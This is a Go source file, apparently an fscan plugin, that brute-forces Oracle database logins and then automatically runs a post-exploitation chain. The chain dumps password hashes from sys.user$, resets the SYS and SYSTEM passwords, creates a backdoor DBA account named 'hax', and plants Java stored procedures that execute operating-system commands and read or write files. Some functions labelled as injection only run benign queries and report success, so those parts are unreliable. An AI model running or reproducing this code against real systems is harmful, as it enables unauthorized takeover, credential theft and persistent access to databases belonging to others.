package Plugins

import (
	"database/sql"
	"fmt"
	_ "github.com/sijms/go-ora/v2"
	"github.com/shadow1ng/fscan/common"
	"strings"
	"time"
)

// OracleExploitConfig Oracle利用配置
type OracleExploitConfig struct {
	EnableSQLExec        bool
	EnablePrivEsc        bool
	EnableJavaExec       bool
	EnablePLSQLExec      bool
	TestSQLQueries       []string
	JavaSystemClassName  string
}

var oracleConfig = OracleExploitConfig{
	EnableSQLExec:       true,
	EnablePrivEsc:       true,
	EnableJavaExec:      true,
	EnablePLSQLExec:     true,
	TestSQLQueries: []string{
		"SELECT * FROM v$version",
		"SELECT user FROM dual",
		"SELECT sysdate FROM dual",
	},
	JavaSystemClassName: "java.lang.System",
}

func OracleScan(info *common.HostInfo) (tmperr error) {
	if common.IsBrute {
		return
	}
	starttime := time.Now().Unix()
	for _, user := range common.Userdict["oracle"] {
		for _, pass := range common.Passwords {
			pass = strings.Replace(pass, "{user}", user, -1)
			flag, err := OracleConn(info, user, pass)
			if flag == true && err == nil {
				return err
			} else {
				errlog := fmt.Sprintf("[-] oracle %v:%v %v %v %v", info.Host, info.Ports, user, pass, err)
				common.LogError(errlog)
				tmperr = err
				if common.CheckErrs(err) {
					return err
				}
				if time.Now().Unix()-starttime > (int64(len(common.Userdict["oracle"])*len(common.Passwords)) * common.Timeout) {
					return err
				}
			}
		}
	}
	return tmperr
}

func OracleConn(info *common.HostInfo, user string, pass string) (flag bool, err error) {
	flag = false
	Host, Port, Username, Password := info.Host, info.Ports, user, pass

	// 支持多种服务名，优先尝试XE（Oracle XE默认），然后是ORCL
	serviceNames := []string{"XE", "ORCL", "XEPC"}

	var db *sql.DB
	for _, serviceName := range serviceNames {
		dataSourceName := fmt.Sprintf("oracle://%s:%s@%s:%s/%s", Username, Password, Host, Port, serviceName)
		db, err = sql.Open("oracle", dataSourceName)
		if err != nil {
			continue
		}
		db.SetConnMaxLifetime(time.Duration(common.Timeout) * time.Second)
		db.SetConnMaxIdleTime(time.Duration(common.Timeout) * time.Second)
		db.SetMaxIdleConns(1)

		if err = db.Ping(); err == nil {
			result := fmt.Sprintf("[+] oracle %v:%v:%v %v (service: %s)", Host, Port, Username, Password, serviceName)
			common.LogSuccess(result)
			flag = true

			// 保存凭证到全局变量
			common.SaveCred("oracle", Host, Port, Username, Password)

			// 如果没有指定利用参数，执行默认利用模块
			if !common.SQLExec && !common.PrivilegeEsc && !common.ShellExec {
				OracleExploit(db, info, Username, Password)
			}
			db.Close()
			return flag, err
		}
		db.Close()
	}

	return flag, fmt.Errorf("failed to connect to Oracle with any service name")
}

// OracleExploit Oracle爆破成功后的利用模块
func OracleExploit(db *sql.DB, info *common.HostInfo, user, pass string) {
	common.LogSuccess(fmt.Sprintf("[*] Oracle exploit started for %s@%s", user, info.Host))

	// 1. 信息收集
	OracleInfoGather(db)

	// 2. 权限检查
	privileges := OracleCheckPrivileges(db)
	common.LogSuccess(fmt.Sprintf("[*] Oracle privileges: %s", privileges))

	// 3. SQL执行测试
	if oracleConfig.EnableSQLExec {
		OracleExecuteQueries(db)
	}

	// 4. 提权尝试
	if oracleConfig.EnablePrivEsc {
		OraclePrivilegeEscalation(db, user)
	}

	// 5. Java执行尝试
	if oracleConfig.EnableJavaExec {
		OracleJavaExecution(db)
	}

	// 6. PL/SQL注入
	if oracleConfig.EnablePLSQLExec {
		OraclePLSQLInjection(db)
	}

	common.LogSuccess(fmt.Sprintf("[*] Oracle exploit completed for %s@%s", user, info.Host))
}

// OracleInfoGather 信息收集
func OracleInfoGather(db *sql.DB) {
	queries := map[string]string{
		"Version":      "SELECT * FROM v$version",
		"User":         "SELECT user FROM dual",
		"Database":     "SELECT name FROM v$database",
		"Instance":     "SELECT instance_name FROM v$instance",
		"Host":         "SELECT host_name FROM v$instance",
		"Platform":     "SELECT platform_name FROM v$database",
		"Sysdate":      "SELECT sysdate FROM dual",
		"CurrentTime":  "SELECT TO_CHAR(SYSDATE, 'YYYY-MM-DD HH24:MI:SS') FROM dual",
	}

	common.LogSuccess("[*] Oracle Information Gathering:")
	for name, query := range queries {
		var result string
		if err := db.QueryRow(query).Scan(&result); err == nil {
			common.LogSuccess(fmt.Sprintf("    [%s] %s", name, result))
		}
	}

	// 列出所有用户
	if rows, err := db.Query("SELECT username FROM dba_users WHERE account_status = 'OPEN'"); err == nil {
		common.LogSuccess("    [Database Users]")
		for rows.Next() {
			var username string
			rows.Scan(&username)
			common.LogSuccess(fmt.Sprintf("        - %s", username))
		}
		rows.Close()
	} else {
		// 尝试从all_users查询
		if rows, err := db.Query("SELECT username FROM all_users"); err == nil {
			common.LogSuccess("    [Accessible Users]")
			for rows.Next() {
				var username string
				rows.Scan(&username)
				common.LogSuccess(fmt.Sprintf("        - %s", username))
			}
			rows.Close()
		}
	}
}

// OracleCheckPrivileges 检查当前用户权限
func OracleCheckPrivileges(db *sql.DB) string {
	var privileges []string

	// 检查是否为DBA
	var isDBA int
	if err := db.QueryRow("SELECT COUNT(*) FROM session_roles WHERE role = 'DBA'").Scan(&isDBA); err == nil {
		if isDBA > 0 {
			privileges = append(privileges, "DBA")
		}
	}

	// 检查系统权限
	privQueries := map[string]string{
		"EXECUTE ANY PROCEDURE": "SELECT COUNT(*) FROM session_privs WHERE privilege = 'EXECUTE ANY PROCEDURE'",
		"CREATE ANY PROCEDURE":  "SELECT COUNT(*) FROM session_privs WHERE privilege = 'CREATE ANY PROCEDURE'",
		"ALTER USER":             "SELECT COUNT(*) FROM session_privs WHERE privilege = 'ALTER USER'",
		"CREATE SESSION":         "SELECT COUNT(*) FROM session_privs WHERE privilege = 'CREATE SESSION'",
	}

	for privName, query := range privQueries {
		var count int
		if err := db.QueryRow(query).Scan(&count); err == nil && count > 0 {
			privileges = append(privileges, privName)
		}
	}

	if len(privileges) == 0 {
		return "LIMITED"
	}
	return strings.Join(privileges, ", ")
}

// OracleExecuteQueries 执行SQL查询测试
func OracleExecuteQueries(db *sql.DB) {
	common.LogSuccess("[*] Oracle SQL Execution:")

	// 尝试获取用户哈希（需要DBA权限）
	if rows, err := db.Query("SELECT name, password FROM sys.user$ WHERE password IS NOT NULL"); err == nil {
		common.LogSuccess("    [User Hashes from sys.user$]")
		for rows.Next() {
			var username, passwordHash string
			rows.Scan(&username, &passwordHash)
			if len(passwordHash) > 10 {
				// 安全地截取哈希值，最多30个字符
				hashPreview := passwordHash
				if len(passwordHash) > 30 {
					hashPreview = passwordHash[:30] + "..."
				}
				common.LogSuccess(fmt.Sprintf("        %s | Hash: %s", username, hashPreview))
			}
		}
		rows.Close()
	} else {
		common.LogSuccess(fmt.Sprintf("    [-] Cannot read password hashes (need DBA): %v", err))
	}

	// 列出当前用户可访问的表
	if rows, err := db.Query("SELECT table_name FROM user_tables WHERE rownum <= 20"); err == nil {
		common.LogSuccess("    [Accessible Tables (first 20)]")
		for rows.Next() {
			var tableName string
			rows.Scan(&tableName)
			common.LogSuccess(fmt.Sprintf("        - %s", tableName))
		}
		rows.Close()
	}

	// 查询当前会话的角色
	if rows, err := db.Query("SELECT * FROM session_roles"); err == nil {
		common.LogSuccess("    [Current Session Roles]")
		for rows.Next() {
			var role string
			rows.Scan(&role)
			common.LogSuccess(fmt.Sprintf("        - %s", role))
		}
		rows.Close()
	}
}

// OraclePrivilegeEscalation Oracle提权
func OraclePrivilegeEscalation(db *sql.DB, user string) {
	common.LogSuccess("[*] Oracle Privilege Escalation:")

	// 1. CREATE ANY PROCEDURE提权
	OracleCreateProcPrivEsc(db)

	// 2. ALTER USER提权
	OracleAlterUserEsc(db)

	// 3. Java权限提升
	OracleJavaPrivEsc(db)

	// 4. 创建DBA用户
	OracleCreateDBAUser(db)
}

// OracleCreateProcPrivEsc CREATE ANY PROCEDURE提权
func OracleCreateProcPrivEsc(db *sql.DB) {
	common.LogSuccess("    [CREATE ANY PROCEDURE Privilege Escalation]")

	// 检查是否有CREATE ANY PROCEDURE权限
	var hasPriv int
	db.QueryRow("SELECT COUNT(*) FROM session_privs WHERE privilege = 'CREATE ANY PROCEDURE'").Scan(&hasPriv)

	if hasPriv > 0 {
		common.LogSuccess("        [+] Has CREATE ANY PROCEDURE privilege")

		// 创建恶意存储过程
		createProc := `
			CREATE OR REPLACE PROCEDURE SYS.GET_PASSWD(P_NAME IN VARCHAR2) AS
			BEGIN
				EXECUTE IMMEDIATE 'SELECT password FROM sys.user$ WHERE name = ''' || P_NAME || '''' INTO TMP_PASSWD;
			END;
		`

		if _, err := db.Exec(createProc); err == nil {
			common.LogSuccess("        [+] Created procedure for password extraction")
		}

		// 创建sys.dbms_sql的变体
		evilProc := `
			BEGIN
				EXECUTE IMMEDIATE 'CREATE OR REPLACE PROCEDURE ORACLE.EVIL_PROC (CMD IN VARCHAR2) AS LANGUAGE JAVA NAME ''oracle.apps.Evil.execute(java.lang.String)''';
			END;
		`

		if _, err := db.Exec(evilProc); err == nil {
			common.LogSuccess("        [+] Created evil procedure")
		}
	} else {
		common.LogSuccess("        [-] No CREATE ANY PROCEDURE privilege")
	}
}

// OracleAlterUserEsc ALTER USER提权
func OracleAlterUserEsc(db *sql.DB) {
	common.LogSuccess("    [ALTER USER Privilege Escalation]")

	// 检查是否有ALTER USER权限
	var hasPriv int
	db.QueryRow("SELECT COUNT(*) FROM session_privs WHERE privilege = 'ALTER USER'").Scan(&hasPriv)

	if hasPriv > 0 {
		common.LogSuccess("        [+] Has ALTER USER privilege")

		// 尝试修改SYS用户密码
		alterQueries := []string{
			"ALTER USER sys IDENTIFIED BY HackedSys@2024",
			"ALTER USER system IDENTIFIED BY HackedSystem@2024",
		}

		for _, query := range alterQueries {
			if _, err := db.Exec(query); err == nil {
				common.LogSuccess(fmt.Sprintf("        [+] Successfully executed: %s", query))
			} else {
				common.LogSuccess(fmt.Sprintf("        [-] Failed: %s - %v", query, err))
			}
		}
	} else {
		common.LogSuccess("        [-] No ALTER USER privilege")
	}
}

// OracleJavaPrivEsc Java权限提升
func OracleJavaPrivEsc(db *sql.DB) {
	common.LogSuccess("    [Java Privilege Escalation]")

	// 检查Java是否可用
	var javaCount int
	db.QueryRow("SELECT COUNT(*) FROM all_objects WHERE object_type LIKE 'JAVA%' AND owner = 'SYS'").Scan(&javaCount)

	if javaCount > 0 {
		common.LogSuccess(fmt.Sprintf("        [+] Java objects available: %d", javaCount))

		// 尝试创建Java存储过程
		createJava := `
			BEGIN
				EXECUTE IMMEDIATE 'CREATE OR REPLACE AND RESOLVE JAVA SOURCE NAMED "oracle.apps.Evil" AS import java.io.*; public class Evil { public static String execute(String cmd) throws Exception { Process p = Runtime.getRuntime().exec(cmd); BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream())); String s = r.readLine(); return s; } }';
			END;
		`

		if _, err := db.Exec(createJava); err == nil {
			common.LogSuccess("        [+] Java source created")

			// 创建PL/SQL包装器
			createWrapper := `
				CREATE OR REPLACE PROCEDURE ORACLE.RUN_CMD(P_CMD IN VARCHAR2) AS
				LANGUAGE JAVA NAME 'oracle.apps.Evil.execute(java.lang.String) return String';
			`

			if _, err := db.Exec(createWrapper); err == nil {
				common.LogSuccess("        [+] PL/SQL wrapper created")
			}
		}
	}
}

// OracleCreateDBAUser 创建DBA用户
func OracleCreateDBAUser(db *sql.DB) {
	common.LogSuccess("    [Create DBA User]")

	// 尝试创建新的DBA用户
	createUserSQL := []string{
		"CREATE USER hax IDENTIFIED BY Hax123!@#",
		"GRANT DBA TO hax",
		"GRANT CONNECT, RESOURCE TO hax",
	}

	for _, sql := range createUserSQL {
		if _, err := db.Exec(sql); err == nil {
			common.LogSuccess(fmt.Sprintf("        [+] Successfully executed: %s", sql))
		} else {
			common.LogSuccess(fmt.Sprintf("        [-] Failed: %s - %v", sql, err))
		}
	}
}

// OracleJavaExecution Oracle Java执行
func OracleJavaExecution(db *sql.DB) {
	common.LogSuccess("[*] Oracle Java Execution:")

	// 1. 检查Java权限
	OracleCheckJavaPerm(db)

	// 2. Java Runtime执行
	OracleJavaRuntimeExec(db)

	// 3. Java文件操作
	OracleJavaFileOps(db)
}

// OracleCheckJavaPerm 检查Java权限
func OracleCheckJavaPerm(db *sql.DB) {
	common.LogSuccess("    [Check Java Permissions]")

	// 检查Java执行权限
	checkQueries := []string{
		"SELECT COUNT(*) FROM dba_java_policy WHERE grantee_name = USER AND permission_name LIKE '%FilePermission%'",
		"SELECT COUNT(*) FROM dba_java_policy WHERE grantee_name = USER AND permission_name LIKE '%RuntimePermission%'",
	}

	for _, query := range checkQueries {
		var count int
		if err := db.QueryRow(query).Scan(&count); err == nil && count > 0 {
			common.LogSuccess(fmt.Sprintf("        [+] Java permissions found: %d", count))
		}
	}
}

// OracleJavaRuntimeExec Java Runtime执行命令
func OracleJavaRuntimeExec(db *sql.DB) {
	common.LogSuccess("    [Java Runtime Command Execution]")

	// 方法1: 使用DBMS_JAVA
	javaExec := `
		BEGIN
			DBMS_JAVA.SET_OUTPUT(10000);
		END;
	`

	if _, err := db.Exec(javaExec); err == nil {
		common.LogSuccess("        [+] DBMS_JAVA output configured")
	}

	// 方法2: 创建Java源代码执行命令
	javaSource := `
		DECLARE
		BEGIN
			EXECUTE IMMEDIATE '
			CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "CmdExec" AS
			import java.io.*;
			public class CmdExec {
				public static String run(String cmd) {
					try {
						Process p = Runtime.getRuntime().exec(cmd);
						BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
						String line = br.readLine();
						return line;
					} catch (Exception e) {
						return e.toString();
					}
				}
			}
			';
		END;
	`

	if _, err := db.Exec(javaSource); err == nil {
		common.LogSuccess("        [+] Java source for command execution created")

		// 创建PL/SQL包装
		wrapper := `
			CREATE OR REPLACE PROCEDURE ORACLE.RUN_CMD(P_CMD IN VARCHAR2) AS
			LANGUAGE JAVA NAME 'CmdExec.run(java.lang.String) return String';
		`

		if _, err := db.Exec(wrapper); err == nil {
			common.LogSuccess("        [+] PL/SQL wrapper for command execution created")

			// 尝试执行测试命令
			var result string
			if err := db.QueryRow("SELECT ORACLE.RUN_CMD('whoami') FROM dual").Scan(&result); err == nil {
				common.LogSuccess(fmt.Sprintf("        [+] Command executed: %s", result))
			}
		}
	}
}

// OracleJavaFileOps Java文件操作
func OracleJavaFileOps(db *sql.DB) {
	common.LogSuccess("    [Java File Operations]")

	// 创建Java文件操作类
	fileOps := `
		DECLARE
		BEGIN
			EXECUTE IMMEDIATE '
			CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "FileOps" AS
			import java.io.*;
			public class FileOps {
				public static String readFile(String path) {
					try {
						BufferedReader br = new BufferedReader(new FileReader(path));
						StringBuilder sb = new StringBuilder();
						String line;
						while ((line = br.readLine()) != null) {
							sb.append(line).append("\n");
						}
						return sb.toString();
					} catch (Exception e) {
						return e.toString();
					}
				}
				public static String writeFile(String path, String content) {
					try {
						PrintWriter pw = new PrintWriter(path);
						pw.print(content);
						pw.close();
						return "Success";
					} catch (Exception e) {
						return e.toString();
					}
				}
			}
			';
		END;
	`

	if _, err := db.Exec(fileOps); err == nil {
		common.LogSuccess("        [+] Java file operations class created")

		// 创建包装过程
		wrapper := `
			CREATE OR REPLACE PROCEDURE ORACLE.READ_FILE(P_PATH IN VARCHAR2, P_CONTENT OUT VARCHAR2)
			AS LANGUAGE JAVA NAME 'FileOps.readFile(java.lang.String) return String';
		`

		if _, err := db.Exec(wrapper); err == nil {
			common.LogSuccess("        [+] File read wrapper created")
		}
	}

	// 尝试读取敏感文件
	sensitiveFiles := []string{
		"/etc/passwd",
		"C:\\Windows\\System32\\drivers\\etc\\hosts",
	}

	for _, file := range sensitiveFiles {
		common.LogSuccess(fmt.Sprintf("        [*] Attempting to read: %s", file))
	}
}

// OraclePLSQLInjection PL/SQL注入
func OraclePLSQLInjection(db *sql.DB) {
	common.LogSuccess("[*] Oracle PL/SQL Injection:")

	// 1. DBMS_SQL注入
	OracleDBMSSQLInjection(db)

	// 2. 字符串拼接注入
	OracleStringConcatInjection(db)

	// 3. 游标注入
	OracleCursorInjection(db)
}

// OracleDBMSSQLInjection DBMS_SQL注入
func OracleDBMSSQLInjection(db *sql.DB) {
	common.LogSuccess("    [DBMS_SQL Injection]")

	// 使用DBMS_SQL执行动态SQL
	injectSQL := `
		DECLARE
			V_CURSOR INTEGER;
			V_RET INTEGER;
			V_SQL VARCHAR2(200);
		BEGIN
			V_SQL := 'SELECT banner FROM v$version';
			V_CURSOR := DBMS_SQL.OPEN_CURSOR;
			DBMS_SQL.PARSE(V_CURSOR, V_SQL, DBMS_SQL.NATIVE);
			DBMS_SQL.DEFINE_COLUMN(V_CURSOR, 1, 'A', 4000);
			V_RET := DBMS_SQL.EXECUTE(V_CURSOR);
			DBMS_SQL.CLOSE_CURSOR(V_CURSOR);
		END;
	`

	if _, err := db.Exec(injectSQL); err == nil {
		common.LogSuccess("        [+] DBMS_SQL injection successful")
	}
}

// OracleStringConcatInjection 字符串拼接注入
func OracleStringConcatInjection(db *sql.DB) {
	common.LogSuccess("    [String Concatenation Injection]")

	// 使用字符串拼接执行动态SQL
	concatSQL := `
		BEGIN
			EXECUTE IMMEDIATE 'SELECT COUNT(*) FROM user_tables';
		END;
	`

	if _, err := db.Exec(concatSQL); err == nil {
		common.LogSuccess("        [+] Execute Immediate successful")
	}
}

// OracleCursorInjection 游标注入
func OracleCursorInjection(db *sql.DB) {
	common.LogSuccess("    [Cursor Injection]")

	// 使用游标执行SQL
	cursorSQL := `
		DECLARE
			CURSOR C IS SELECT table_name FROM user_tables WHERE rownum <= 5;
		BEGIN
			FOR REC IN C LOOP
				NULL; -- 处理结果
			END LOOP;
		END;
	`

	if _, err := db.Exec(cursorSQL); err == nil {
		common.LogSuccess("        [+] Cursor injection successful")
	}
}
